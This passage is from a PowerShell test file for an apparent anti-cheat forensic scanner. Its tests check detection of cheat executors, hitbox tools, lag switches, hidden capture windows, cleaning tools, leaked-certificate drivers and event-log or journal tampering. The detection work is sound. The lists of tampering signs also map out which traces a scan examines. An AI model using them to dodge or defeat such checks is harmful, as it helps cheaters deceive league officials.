T executed libdrivers 'an unsigned driver that starts with Windows and is not loaded any more is reported; loaded, signed and on-demand ones are not' {
    . $lib; New-LibContext; FInit; $w = $global:FWinDir
    $script:svc = @{ 'k\hit' = @("$w\System32\drivers\badhit.sys", 1); 'k\loaded' = @("$w\System32\drivers\loaded.sys", 0); 'k\fine' = @("$w\System32\drivers\fine.sys", 0); 'k\demand' = @("$w\System32\drivers\baddemand.sys", 3) }
    function Get-ChildItem { @($script:svc.Keys | ForEach-Object { [PSCustomObject]@{ Name = $_; PSPath = $_ } }) }; function Get-ItemProperty { param($LiteralPath) $v = $script:svc[[string]$LiteralPath]; [PSCustomObject]@{ Type = 1; ImagePath = $v[0]; Start = $v[1] } }
    function FExists { $true }; function FSig($p) { if ($p -match 'bad') { New-FSig 'NotSigned' } else { New-FSig 'Valid' 'Maker' } }; function Get-WinEvent { throw 'NoMatchingEventsFound' }
    function Get-CimInstance { [PSCustomObject]@{ State = 'Running'; Name = 'loaded'; PathName = "$w\System32\drivers\loaded.sys" } }
    FScanDrivers; $h = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' -and $_.Title -match 'not loaded now' }); $h.Count -eq 1 -and $h[0].Detail -match 'badhit' }
T executed signals 'names of hitbox tools are recognised' {
    Import-Assignment '$global:SeedSignals'; $rx = @($global:SeedSignals | Where-Object { $_.Id -eq 'hit-names' })[0].Rx
    @('hitbox bypass', 'extended_hitbox', 'HitboxExpander', 'hitbox-changer' | Where-Object { $_ -notmatch $rx }).Count -eq 0 -and @('ShowHitbox', 'hitboxes', 'hitbox' | Where-Object { $_ -match $rx }).Count -eq 0 }
T executed correlation 'two names for one file in the same installed program folder are no flag; the same file in two places is' {
    $global:EventRecords = @([PSCustomObject]@{ File = '' }); $global:ProcRows = @(); function Set-Health {}
    $mk = { param($a, $b) [PSCustomObject]@{ Strength = 'Strong'; DifferentPaths = $true; Basis = 'same SHA-256'; Key = 'K'; Records = @($a, $b | ForEach-Object { [PSCustomObject]@{ Kind = 'Service installed'; Log = 'System'; EventId = 7045; RecordId = 1; TimeLocal = '2026-12-24 01:00:00'; Path = $_ } }) } }
    $pf = Join-Path $env:ProgramFiles 'WindowsApps\Ms.G_1\'; $script:cc = @((& $mk ($pf + 'a.exe') ($pf + 'b.exe'))); function Get-Correlations { $script:cc }
    Invoke-Correlation; $n1 = $global:Findings.Count; $script:cc = @((& $mk ($pf + 'a.exe') 'C:\Users\a\b.exe')); Invoke-Correlation; $n2 = $global:Findings.Count
    $script:cc = @((& $mk 'C:\Users\a\c.exe' 'C:\Users\a\d.exe')); Invoke-Correlation; $n1 -eq 0 -and $n2 -eq 1 -and $global:Findings.Count -eq 2 }

# ---- V12.3.9: four checks taken from another league's scanner (written anew), and a calmer screen ----
T executed hiddenwin 'a window hidden from recordings is a strong concern when nobody signed its program, and a lead for a signed one' {
    function Get-ProcVerdict($n, $p, $i) { [PSCustomObject]@{ Class = $(if ($n -eq 'obs64.exe') { 'OBS' } else { 'Unverified' }); Verified = ($n -eq 'obs64.exe'); Reason = 'r' } }
    Report-HiddenWindow '40|1|0x11|Menu|aim' 'menu.exe' 'C:\Users\a\menu.exe'; Report-HiddenWindow '41|2|0x11|Qt|OBS' 'obs64.exe' 'C:\Program Files\obs\obs64.exe'
    $c = @($global:Findings | ForEach-Object { Get-Classification $_ (Get-FindingInfo $_) }); $global:Findings.Count -eq 2 -and $c[0] -eq 'Strong concern' -and $c[1] -eq 'Investigative lead' -and $global:Findings[0].Detail -match 'capture setting 0x11' }
T executed hiddenwin 'windows hidden from recordings are looked for at every scan and by the live watcher during the match' {
    $sc = $source.Substring($source.IndexOf('function Scan-Overlays')); $sc = $sc.Substring(0, $sc.IndexOf("`n}"))
    $sc -match '\[RecForensic\]::CaptureHidden\(\)' -and $source -match "Rec 'HIDDENWIN'" -and $source -match "'HIDDENWIN' \{ Report-HiddenWindow" }
T executed polling 'a program that runs tasklist again and again through a command window is named; five times, or this script itself, is not' {
    $t0 = (Get-Date).AddMinutes(-3); $recs = New-Object System.Collections.ArrayList
    [void]$recs.Add([PSCustomObject]@{ Time = $t0; PID = 500; PPID = 4; Name = 'watch.exe'; Path = 'C:\Users\a\watch.exe'; Cmd = ''; Own = $false })
    for ($i = 0; $i -lt 7; $i++) { [void]$recs.Add([PSCustomObject]@{ Time = $t0.AddSeconds(5 * $i + 1); PID = 600 + $i; PPID = 500; Name = 'cmd.exe'; Path = 'C:\Windows\System32\cmd.exe'; Cmd = 'cmd /c tasklist'; Own = $false }); [void]$recs.Add([PSCustomObject]@{ Time = $t0.AddSeconds(5 * $i + 2); PID = 700 + $i; PPID = 600 + $i; Name = 'tasklist.exe'; Path = 'C:\Windows\System32\tasklist.exe'; Cmd = 'tasklist'; Own = $false }) }
    for ($i = 0; $i -lt 5; $i++) { [void]$recs.Add([PSCustomObject]@{ Time = $t0.AddSeconds(3 * $i); PID = 800 + $i; PPID = 900; Name = 'wmic.exe'; Path = 'C:\Windows\System32\wbem\wmic.exe'; Cmd = 'wmic process list'; Own = $false }) }
    for ($i = 0; $i -lt 9; $i++) { [void]$recs.Add([PSCustomObject]@{ Time = $t0.AddSeconds($i); PID = 950 + $i; PPID = $PID; Name = 'tasklist.exe'; Path = 'C:\Windows\System32\tasklist.exe'; Cmd = 'tasklist'; Own = $true }) }
    $byPid = @{}; foreach ($r in $recs) { if (-not $byPid.ContainsKey([int]$r.PID)) { $byPid[[int]$r.PID] = New-Object System.Collections.ArrayList }; [void]$byPid[[int]$r.PID].Add($r) }
    $so = { param([int]$procId, $when) $best = $null; foreach ($x in @($byPid[$procId])) { if ($x -and $x.Time -le $when) { $best = $x } }; return $best }
    Test-ProcessListPolling $recs $so @{}
    $f = @($global:Findings); $f.Count -eq 1 -and $f[0].Detail -match '^watch\.exe \(process number 500\)' -and $f[0].Detail -match 'tasklist\.exe 7 times' -and (Get-Classification $f[0] (Get-FindingInfo $f[0])) -eq 'Investigative lead' }
T executed polling 'PowerShell asking for the program list counts; PowerShell doing something else does not' {
    $t0 = (Get-Date).AddMinutes(-3); $recs = @(for ($i = 0; $i -lt 6; $i++) { [PSCustomObject]@{ Time = $t0.AddSeconds($i); PID = 300 + $i; PPID = 77; Name = 'powershell.exe'; Path = 'p'; Cmd = $(if ($i -lt 6) { 'powershell -c Get-Process' }); Own = $false } }) + @(for ($i = 0; $i -lt 8; $i++) { [PSCustomObject]@{ Time = $t0.AddSeconds($i); PID = 400 + $i; PPID = 78; Name = 'powershell.exe'; Path = 'p'; Cmd = 'powershell -c Get-Date'; Own = $false } })
    Test-ProcessListPolling $recs { param($a, $b) $null } @{ 77 = [PSCustomObject]@{ PID = 77; PPID = 1; Name = 'helper.exe'; Path = 'C:\h\helper.exe' } }
    @($global:Findings).Count -eq 1 -and $global:Findings[0].Detail -match '^helper\.exe' }
T executed polling 'the program-list check runs when the session guard log is turned into findings' { $source -match 'Test-ProcessListPolling \$recs \$\{function:Local-StartOf\} \$startProcs' }
T executed libhistory 'the Windows 11 launch list is read with its times and counts as a run; a missing list is no gap' {
    . $lib; New-LibContext; $w = Join-Path $sandbox 'win11'; $d = Join-Path $w 'appcompat\pca'; New-Item -ItemType Directory -Path $d -Force | Out-Null
    [IO.File]::WriteAllLines((Join-Path $d 'PcaAppLaunchDic.txt'), @('C:\Users\a\Downloads\Solara.exe|2026-12-20 10:00:00.000', 'not a line'), [Text.Encoding]::Default)
    [IO.File]::WriteAllLines((Join-Path $d 'PcaGeneralDb0.txt'), @('2026-12-21 11:00:00.000|2|%SystemDrive%\Tools\krnl.exe|krnl|maker|1.0|id|0'), [Text.Encoding]::Unicode)
    $global:FWinDir = $w; $r = @(FReadPca); $global:FWinDir = Join-Path $sandbox 'nowin'; $none = @(FReadPca)
    $ok = $r.Count -eq 2 -and $r[0].Source -eq 'PCA' -and $r[0].Time -and $r[0].Time.ToUniversalTime().Hour -eq 10 -and $r[1].Path -match '^[A-Z]:\\Tools\\krnl\.exe$' -and $none.Count -eq 0
    [void](FAnalyzeExec $r 9999); $ok -and @(Get-LibTitles | Where-Object { $_ -like 'Execution history names a program on the*' }).Count -eq 2 -and @($global:FBag | Where-Object { $_.Kind -eq 'GAP' }).Count -eq 0 }
T executed libhistory 'Amcache that cannot be read is a note, never a gap; its entries are read with their SHA-1' {
    . $lib; New-LibContext; $global:FWinDir = Join-Path $sandbox 'nowin2'; $a = @(FReadAmcache)
    $w = Join-Path $sandbox 'win12'; New-Item -ItemType Directory -Path (Join-Path $w 'AppCompat\Programs') -Force | Out-Null; $global:FWinDir = $w
    $b = @(FReadAmcache); $gaps = @($global:FBag | Where-Object { $_.Kind -in 'GAP', 'COVER' }).Count
    $global:FWinDir = Join-Path $sandbox 'win13'; New-Item -ItemType Directory -Path (Join-Path $global:FWinDir 'AppCompat\Programs') -Force | Out-Null
    function FReadAmcacheCore { $l = @('F|c:\users\a\downloads\solara.exe|ABC|Maker||Solara', 'F|bad'); foreach ($x in $l) { $q = $x.Split('|'); if ($q.Count -ge 6) { [PSCustomObject]@{ Source = 'Amcache'; Path = $q[1]; Time = $null; Detail = 'SHA-1 ' + $q[2] } } } }
    $c = @(FReadAmcache); $a.Count -eq 0 -and $b.Count -eq 0 -and $gaps -eq 0 -and @($global:FBag | Where-Object { $_.Kind -eq 'NOTE' -and $_.Title -match 'Amcache' }).Count -ge 2 -and $c.Count -eq 1 }
T executed libhistory 'a folder with a cheat name in a File Explorer record is found; ordinary folder names are not' {
    . $lib; New-LibContext; $b = [Text.Encoding]::Unicode.GetBytes("`0`0Downloads`0`0Solara`0`0") + [Text.Encoding]::Default.GetBytes('SOLARA~1')
    $n = @(FShellItemNames $b); $hits = @($n | Where-Object { (FToolName $_) -eq 'cheat' }); $n -contains 'Downloads' -and @($hits | Where-Object { $_ -ieq 'Solara' }).Count -eq 1 -and @($n | Where-Object { $_ -eq 'Downloads' -and (FToolName $_) }).Count -eq 0 }
T executed libdefender "Defender's own files: a hacking tool is reported, an ordinary virus and one already in the event log are not" {
    . $lib; New-LibContext; $pd = Join-Path $sandbox 'pd'; $sup = Join-Path $pd 'Microsoft\Windows Defender\Support'; New-Item -ItemType Directory -Path $sup -Force | Out-Null
    $now = (Get-Date).ToString('yyyy-MM-ddTHH:mm:ss')
    [IO.File]::WriteAllLines((Join-Path $sup 'MPLog-1.log'), @("$now DETECTION HackTool:Win32/Injector.A file:C:\Users\a\Downloads\inj.exe", "$now DETECTION Trojan:Win32/Wacatac.B!ml file:C:\Users\a\x.exe", "$now DETECTION HackTool:Win64/Known.B file:C:\k.exe", "$now DETECTION Trojan:Win32/Fake file:C:\Users\a\krnl.exe"), [Text.Encoding]::Unicode)
    $old = $env:ProgramData; $env:ProgramData = $pd; try { FScanDefenderFiles @{ 'hacktool:win64/known.b' = 1 } } finally { $env:ProgramData = $old }
    $d = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' } | ForEach-Object { $_.Detail }) -join "`n"; $d -match 'Injector\.A' -and $d -match 'krnl\.exe' -and $d -notmatch 'Wacatac' -and $d -notmatch 'Known\.B' }
T executed libhardware 'a virtual game controller driver is reported as a lead' {
    . $lib; New-LibContext; function Get-PnpDevice { @() }; function Test-Path { param($LiteralPath) [string]$LiteralPath -match 'ViGEmBus$' }; function Get-ItemProperty { [PSCustomObject]@{ ImagePath = '\SystemRoot\System32\drivers\ViGEmBus.sys' } }
    FScanInputHardware; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = $c[0].Area; Title = $c[0].Title; Detail = $c[0].Detail }
    $c.Count -eq 1 -and $c[0].Detail -match 'ViGEmBus\.sys' -and (Get-Classification $f (Get-FindingInfo $f)) -eq 'Investigative lead' }
T executed certs 'a leaked NVIDIA certificate makes a valid-looking signature untrusted; a Windows file is still trusted' {
    $leak = [PSCustomObject]@{ SerialNumber = '43bb437d609866286dd839e1d00309f5' }
    $win = (Get-AuthenticodeSignature -LiteralPath (Join-Path $env:WINDIR 'System32\kernelbase.dll')).SignerCertificate
    $a = Get-CertTrustProblem $leak; $b = Get-CertTrustProblem $win
    function Get-AuthenticodeSignature { [PSCustomObject]@{ Status = 'Valid'; SignerCertificate = [PSCustomObject]@{ SerialNumber = '14781BC862E8DC503A559346F5DCC518'; Subject = 'CN=NVIDIA Corporation' } } }
    $global:SigCache = @{}; $global:SigStamp = @{}; $global:CacheTime = @{}; $f = Join-Path $sandbox 'leaked.sys'; Set-Content -LiteralPath $f -Value 'x'; $s = Get-SigInfo $f
    $a -eq 'LeakedCertificate' -and $b -eq '' -and $s.Status -eq 'LeakedCertificate' }
T executed certs 'only a root that somebody added to this PC is untrusted; a public root Windows trusts without storing it (Proton VPN) is not' {
    $a0 = $global:AuthRootSet; $b0 = $global:AddedRootSet
    try {
        $hand = 'A' * 40; $both = 'B' * 40; $ms = 'C' * 40; $global:AuthRootSet = @{ $both = 1 }; $global:AddedRootSet = @{ $hand = 1; $both = 1; $ms = 1; 'BE36A4562FB2EE05DBB3D32323ADF445084ED656' = 1 }
        $r = @((Get-RootVerdict $hand 'CN=My Root'), (Get-RootVerdict $hand.ToLower() 'CN=Not Microsoft'), (Get-RootVerdict 'CCBBF9E1485AF63CE47ABF8E9E648C2504FC319D' 'CN=Sectigo Public Code Signing Root R46, O=Sectigo Limited, C=GB'), (Get-RootVerdict $both 'CN=Public'), (Get-RootVerdict $ms 'CN=Microsoft Root Certificate Authority 2011, O=Microsoft Corporation'), (Get-RootVerdict 'BE36A4562FB2EE05DBB3D32323ADF445084ED656' 'CN=Thawte Timestamping CA'))
    } finally { $global:AuthRootSet = $a0; $global:AddedRootSet = $b0 }
    ($r -join ',') -eq 'UntrustedRoot,UntrustedRoot,,,,' -and $source.Contains('$bad = Get-RootVerdict $tp ([string]$root.Subject)') -and $global:SharedFunctions -contains 'Get-RootVerdict' }
T executed certs 'drivers signed with a leaked certificate or through a hand-added root are a strong concern' {
    foreach ($t in 'A loaded driver is signed with a leaked NVIDIA certificate (its secret key was published in 2022; cheat drivers use it)', 'A loaded driver is signed through a root certificate that was added to this PC by hand') { $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = 'Drivers'; Title = $t; Detail = 'd' }; if ((Get-Classification $f (Get-FindingInfo $f)) -ne 'Strong concern') { return $false } }
    $libText.Contains("if (`$s.Status -eq 'LeakedCertificate') { FCheck 'Drivers'") -and $libText.Contains('Get-CertTrustProblem $s.SignerCertificate') }
T static screen 'the opening is a short header with no animation' {
    $m = $source.Substring($source.IndexOf('$theme = $themes[$tier]'), 400)
    $source -notmatch 'function Write-Typewriter' -and $source -notmatch 'function Show-LoadingBar' -and $m -notmatch 'Start-Sleep -Milliseconds' -and $m -match 'REC RULES' }
T executed screen 'codes on camera are 16 characters in groups of 4, and the screen at the end shows three codes' {
    $c = Format-ShortCode ('ab' * 32); $e = $source.Substring($source.IndexOf('SHOW THESE CODES ON CAMERA')); $e = $e.Substring(0, $e.IndexOf('Read-Host'))
    $c -eq 'ABAB-ABAB-ABAB-ABAB' -and (Format-ShortCode 'short') -eq 'short' -and $e -match 'RUN CODE' -and $e -match 'START CODE' -and $e -match 'END CODE' -and $e -notmatch 'CUSTODY LAST HASH' -and $e -notmatch 'Seal file fingerprint' }
T static screen 'a section title is one line' { $s0 = $source.Substring($source.IndexOf('function Section($title) {')); $s0 = $s0.Substring(0, $s0.IndexOf("`n}")); @([regex]::Matches($s0, 'Write-Host')).Count -eq 2 }

# ---- V12.3.10: search and file-dialog history, logging that was switched off, cleaning tools ----
T executed usermru 'search box text, Open/Save picks, the program behind the window and recent files with cheat names are found; ordinary ones are not' {
    . $lib; New-LibContext
    $root = 'Software\REC-Rules-Test-' + [guid]::NewGuid().ToString('N'); $hk = [Microsoft.Win32.Registry]::CurrentUser
    $u = { param($t) [Text.Encoding]::Unicode.GetBytes($t + "`0") }
    try {
        $k = $hk.CreateSubKey("$root\WordWheelQuery"); $k.SetValue('0', [byte[]]@((& $u 'solara executor')), 'Binary'); $k.SetValue('1', [byte[]]@((& $u 'holiday photos')), 'Binary'); $k.SetValue('MRUListEx', [byte[]]@([byte[]](0, 0, 0, 0)), 'Binary'); $k.Close()
        $k = $hk.CreateSubKey("$root\ComDlg32\OpenSavePidlMRU\lua"); $k.SetValue('0', [byte[]]@(([byte[]](20, 0, 31, 0) + (& $u 'krnl.lua'))), 'Binary'); $k.SetValue('1', [byte[]]@(([byte[]](20, 0) + (& $u 'shopping.lua'))), 'Binary'); $k.Close()
        $k = $hk.CreateSubKey("$root\ComDlg32\LastVisitedPidlMRU"); $k.SetValue('0', [byte[]]@(((& $u 'Solara.exe') + [byte[]](20, 0, 31, 0, 9, 9))), 'Binary'); $k.SetValue('1', [byte[]]@(((& $u 'notepad.exe') + [byte[]](20, 0))), 'Binary'); $k.Close()
        $k = $hk.CreateSubKey("$root\RecentDocs\.txt"); $k.SetValue('0', [byte[]]@(((& $u 'fluxus.txt') + [byte[]](1, 2, 3, 4))), 'Binary'); $k.SetValue('1', [byte[]]@(((& $u 'notes.txt') + [byte[]](1, 2))), 'Binary'); $k.Close()
        Set-Item function:FMruOpen ([scriptblock]::Create("param([string]`$p) [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('$root\' + (`$p -replace '^.*\\Explorer\\', ''))"))
        FScanUserMru
    } finally { $hk.DeleteSubKeyTree($root, $false) }
    $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $all = ($c | ForEach-Object { $_.Title + ' :: ' + $_.Detail }) -join "`n"
    $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = $c[0].Area; Title = $c[0].Title; Detail = $c[0].Detail }
    $c.Count -eq 4 -and $all -match 'search box[^\n]*solara executor' -and $all -match 'showed an Open or Save window[^\n]*Solara\.exe' -and $all -match 'picked in an Open or Save window[^\n]*krnl\.lua' -and $all -match 'RecentDocs[^\n]*fluxus' -and $all -notmatch 'holiday|shopping|notepad|notes\.txt' -and (Get-Classification $f (Get-FindingInfo $f)) -eq 'Investigative lead' }
T executed usermru 'the search and file-dialog history is read in the background job with the other history records' { $libText.Contains("'FScanShellBags', 'FScanUserMru', 'FScanRenamedFiles'") }
T executed cleaners 'a cleaning tool run during the session, the day before and the week before is reported at three levels; an older run is not' {
    . $lib; New-LibContext @{ SessionStart = (Get-Date).AddMinutes(-30); CleanerRx = $global:CleanerRx }
    $r = @([PSCustomObject]@{ Source = 'BAM'; Path = 'C:\Program Files\CCleaner\CCleaner64.exe'; Time = (Get-Date).AddMinutes(-5); Detail = '' },
           [PSCustomObject]@{ Source = 'UserAssist'; Path = 'C:\Program Files\BleachBit\bleachbit.exe'; Time = (Get-Date).AddHours(-3); Detail = '' },
           [PSCustomObject]@{ Source = 'PCA'; Path = 'C:\Tools\PrivaZer.exe'; Time = (Get-Date).AddDays(-3); Detail = '' },
           [PSCustomObject]@{ Source = 'BAM'; Path = 'C:\Tools\sdelete64.exe'; Time = (Get-Date).AddDays(-20); Detail = '' },
           [PSCustomObject]@{ Source = 'BAM'; Path = 'C:\Program Files\CCleaner\CCleanerMonitor.exe'; Time = (Get-Date).AddHours(-1); Detail = '' })
    [void](FAnalyzeExec $r 30)
    $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' -and $_.Title -like '*cleaning tool*' }); $lv = @{}
    foreach ($x in $c) { $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = $x.Area; Title = $x.Title; Detail = $x.Detail }; $lv[$x.Title -replace '^.* ran ', ''] = (Get-Classification $f (Get-FindingInfo $f)) }
    $c.Count -eq 3 -and $lv['while the check was running'] -eq 'Strong concern' -and $lv['in the 24 hours before the check'] -eq 'Investigative lead' -and $lv['in the 7 days before the check'] -eq 'Informational' -and (($c | ForEach-Object { $_.Detail }) -join ' ') -notmatch 'sdelete|Monitor' }
T executed cleaners 'Prefetch is also searched for cleaning tools, and the cleaner list reaches the background jobs' {
    $t = $source.Substring($source.IndexOf('function Scan-Tamper')); $t = $t.Substring(0, $t.IndexOf("`n}"))
    $t.Contains('-match $global:CleanerRx') -and $t.Contains('Get-CleanerTitle $f.LastWriteTime $global:SessionStart') -and $source.Contains('CleanerRx = $global:CleanerRx;') -and $libText.Contains('$global:CleanerRx = [string]$global:FCtx.CleanerRx') -and $source -match "'Get-FFlagCategory', 'Get-CleanerTitle'" -and ('ccleaner64' -match $global:CleanerRx) -and -not ('cleanmgr' -match $global:CleanerRx) }
T executed logging 'a record-writing service stopped during the check is tampering; one that was already off is a missing source; no Event Log service at all is tampering' {
    $global:SvcFake = @{ EventLog = @('Running', 2); PcaSvc = @('Running', 2); bam = @('Running', 1) }
    function Get-ItemProperty { param($LiteralPath, $ErrorAction) $n = Split-Path -Leaf $LiteralPath; if (-not $global:SvcFake.ContainsKey($n)) { throw 'no' }; [PSCustomObject]@{ Start = $global:SvcFake[$n][1] } }
    function Get-Service { param($Name, $ErrorAction) if (-not $global:SvcFake.ContainsKey($Name)) { throw 'no' }; [PSCustomObject]@{ Status = $global:SvcFake[$Name][0] } }
    function Get-FrozenThreads { $null }; $global:EvidenceSvcState = $null; Test-EvidenceServices; $a = @($global:Findings).Count
    $global:SvcFake.PcaSvc = @('Stopped', 4); Test-EvidenceServices; $b = @($global:Findings | Where-Object { $_.Title -like '*stopped while the check was running*Program Compatibility*' }).Count
    $global:Findings.Clear(); $global:FindingKeys.Clear(); $global:EvidenceSvcState = $null; $global:SvcFake = @{ EventLog = @('Stopped', 4); PcaSvc = @('Running', 2); bam = @('Stopped', 4) }
    Test-EvidenceServices; $f = @($global:Findings); $cl = @($f | ForEach-Object { Get-Classification $_ (Get-FindingInfo $_) })
    $a -eq 0 -and $b -eq 1 -and $f.Count -eq 2 -and $f[0].Area -eq 'Tampering evidence' -and $f[0].Title -like '*Event Log service is not running*' -and $f[1].Area -eq 'Evidence sources' -and $f[1].Detail -match 'start value 4' -and $cl[1] -eq 'Investigative lead' }
T executed logging 'the Event Log service starting without a Windows start-up is a lead; one right after a start-up is not' {
    $now = Get-Date; $ev = { param($t) [PSCustomObject]@{ TimeCreated = $t } }
    $global:FakeStarts = @((& $ev $now.AddDays(-2)), (& $ev $now.AddDays(-1)), (& $ev $now.AddDays(-13.99))); $global:FakeBoots = @((& $ev $now.AddDays(-2).AddSeconds(-40)))
    function Read-Events { param($Filter, $Max, $What, [switch]$Optional) if ($Filter.Id -eq 6005) { $global:FakeStarts } else { $global:FakeBoots } }
    function Get-WinEvent { [PSCustomObject]@{ TimeCreated = $now.AddDays(-14) } }
    Get-LogRestartFacts $now.AddDays(-14); $f = @($global:Findings)
    $f.Count -eq 1 -and $f[0].Detail -match ('^at ' + [regex]::Escape($now.AddDays(-1).ToString('yyyy-MM-dd HH:mm:ss'))) -and (Get-Classification $f[0] (Get-FindingInfo $f[0])) -eq 'Investigative lead' }
T executed logging 'a file-change journal much younger than Windows is a lead; an old one, one made with Windows, or an unreadable ID is not' {
    $global:FakeInstall = (Get-Date).AddYears(-1); function Get-CimInstance { [PSCustomObject]@{ InstallDate = $global:FakeInstall } }
    $global:SessionStart = (Get-Date).AddMinutes(-10); $id = { param($d) '0x{0:x16}' -f $d.ToFileTime() }
    Test-UsnJournalAge (& $id (Get-Date).AddDays(-2)); $a = @($global:Findings).Count
    Test-UsnJournalAge (& $id (Get-Date).AddDays(-60)); Test-UsnJournalAge 'garbage'; Test-UsnJournalAge (& $id (Get-Date).AddMinutes(-2)); $b = @($global:Findings).Count
    $global:FakeInstall = (Get-Date).AddDays(-2.5); Test-UsnJournalAge (& $id (Get-Date).AddDays(-2.2)); $c = @($global:Findings).Count
    $a -eq 1 -and $b -eq 1 -and $c -eq 1 -and (Get-Classification $global:Findings[0] (Get-FindingInfo $global:Findings[0])) -eq 'Investigative lead' }
T executed logging 'the live event-log test passes when the entry appears, flags a frozen log, and calls a full or switched-off log a missing source' {
    function Start-Process { param($FilePath, $ArgumentList, $WindowStyle, [switch]$PassThru, $ErrorAction) $global:LastArgs = [string]$ArgumentList; [PSCustomObject]@{} | Add-Member -MemberType ScriptMethod -Name WaitForExit -Value { param($ms) $true } -PassThru }
    function Start-Sleep {}
    function Get-WinEvent { param($ListLog, $FilterHashtable, $MaxEvents, $ErrorAction) if ($ListLog) { return $global:FakeLog }; if ($global:LogWorks) { [PSCustomObject]@{} | Add-Member -MemberType ScriptMethod -Name ToXml -Value { '<x>' + $global:LastArgs + '</x>' } -PassThru } }
    $global:FakeLog = [PSCustomObject]@{ IsEnabled = $true; LogMode = 'Circular'; RecordCount = 10; FileSize = 1000; MaximumSizeInBytes = 15MB }
    $global:LogWorks = $true; Test-EventLogAlive 0; $a = @($global:Findings).Count; $ok1 = $global:LastArgs -match 'REC Rules log test [0-9a-f]{12}'
    $global:LogWorks = $false; Test-EventLogAlive 0; $f = @($global:Findings); $b = ($f.Count -eq 1 -and $f[0].Area -eq 'Tampering evidence' -and (Get-Classification $f[0] (Get-FindingInfo $f[0])) -eq 'Investigative lead')
    $global:Findings.Clear(); $global:FindingKeys.Clear(); $global:FakeLog = [PSCustomObject]@{ IsEnabled = $true; LogMode = 'Retain'; RecordCount = 10; FileSize = 15MB; MaximumSizeInBytes = 15MB }
    Test-EventLogAlive 0; $c = (@($global:Findings).Count -eq 1 -and $global:Findings[0].Area -eq 'Evidence sources')
    $global:Findings.Clear(); $global:FindingKeys.Clear(); $global:FakeLog = [PSCustomObject]@{ IsEnabled = $false; LogMode = 'Circular'; RecordCount = 0; FileSize = 0; MaximumSizeInBytes = 15MB }
    Test-EventLogAlive 0; $d = (@($global:Findings).Count -eq 1 -and $global:Findings[0].Title -like '*switched off*')
    $a -eq 0 -and $ok1 -and $b -and $c -and $d }
T executed logging 'the tamper scan runs the service, restart, journal and live log checks' {
    $t = $source.Substring($source.IndexOf('function Scan-Tamper')); $t = $t.Substring(0, $t.IndexOf("`n}"))
    $t.Contains('Test-EvidenceServices') -and $t.Contains('Get-LogRestartFacts (Get-Date).AddDays(-14)') -and $t.Contains('Test-UsnJournalAge $uj.Id') -and $t.Contains('Test-EventLogAlive') }

# ---- V12.3.11: false alarms and buried findings from a real Tier 2 package ----
T executed whql 'an NVIDIA program with the hardware signature of Microsoft is NVIDIA in its own folder; a copy elsewhere, or a file that names another maker, is not' {
    $sig = [PSCustomObject]@{ Status = 'Valid'; Cn = 'Microsoft Windows Hardware Compatibility Publisher'; Publisher = '' }; $global:FakeMaker = 'NVIDIA Corporation'
    function Get-Item { [PSCustomObject]@{ VersionInfo = [PSCustomObject]@{ CompanyName = $global:FakeMaker } } }
    $in = 'C:\Program Files\NVIDIA Corporation\NvContainer\nvcontainer.exe'
    $ok = Get-ProcVerdict 'nvcontainer.exe' $in 0 $sig; $away = Get-ProcVerdict 'nvcontainer.exe' 'C:\Program Files\Other\nvcontainer.exe' 0 $sig; $user = Get-ProcVerdict 'nvcontainer.exe' 'C:\Users\a\Downloads\NVIDIA Corporation\nvcontainer.exe' 0 $sig
    $global:FakeMaker = ''; $blank = Get-ProcVerdict 'nvcontainer.exe' $in 0 $sig; $blankAway = Get-ProcVerdict 'nvcontainer.exe' 'C:\Program Files\Other\nvcontainer.exe' 0 $sig
    $global:FakeMaker = 'Somebody'; $other = Get-ProcVerdict 'nvcontainer.exe' $in 0 $sig
    $global:FakeMaker = 'NVIDIA Corporation'; $bad = Get-ProcVerdict 'nvcontainer.exe' $in 0 ([PSCustomObject]@{ Status = 'NotSigned'; Cn = ''; Publisher = '' })
    $ok.Verified -and $ok.Class -eq 'NVIDIA' -and $blank.Verified -and $blankAway.Mismatch -and $away.Mismatch -and $user.Mismatch -and $other.Mismatch -and $bad.Mismatch }
T executed lagswitch 'clumsy gets one flag of its own with every run date, taken from the driver record when Windows kept no other time' {
    . $lib; New-LibContext; $d = 'C:\Users\a\AppData\Local\Temp\Rar$EXa1.1.rartemp'; $e = 'C:\Users\a\AppData\Local\Temp\Rar$EXa2.2.rartemp'
    $r = @([PSCustomObject]@{ Source = 'PCA'; Path = "$d\clumsy.exe"; Time = (Get-Date).AddDays(-9); Detail = '' }, [PSCustomObject]@{ Source = 'UserAssist'; Path = "$e\clumsy.exe"; Time = $null; Detail = '' }, [PSCustomObject]@{ Source = 'JumpList'; Path = 'C:\Users\a\Pictures\clumsy-0.3-win64-a.zip'; Time = $null; Detail = '' })
    $when = (Get-Date).AddDays(-5); [void](FAnalyzeExec $r 14 @([PSCustomObject]@{ Time = $when; Path = "$e\WinDivert64.sys" }))
    $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $f = [PSCustomObject]@{ Kind = 'CHECK'; Area = $c[0].Area; Title = $c[0].Title; Detail = $c[0].Detail }; $i = Get-FindingInfo $f
    $c.Count -eq 1 -and $c[0].Title -like '*ran in the 30 days before the check' -and $c[0].Detail -match ('^2 run record\(s\), newest first: ' + $when.ToString('yyyy-MM-dd HH:mm')) -and $c[0].Detail -match 'driver was loaded' -and $c[0].Detail -match 'archives: .*clumsy-0\.3' -and [int]$i.Pri -eq 1 -and (Get-Classification $f $i) -eq 'Investigative lead' }
T executed lagswitch 'a lag switch during the check is a strong concern; an old run and a mere archive are leads of lower order' {
    $o = @(); foreach ($m in @(-5, -100000, $null)) {
        . $lib; New-LibContext; $when = $null; if ($null -ne $m) { $when = (Get-Date).AddMinutes($m) }
        [void](FAnalyzeExec @([PSCustomObject]@{ Source = $(if ($when) { 'PCA' } else { 'JumpList' }); Path = $(if ($when) { 'C:\Tools\clumsy.exe' } else { 'C:\Users\a\Downloads\clumsy-0.3.zip' }); Time = $when; Detail = '' }) 14)
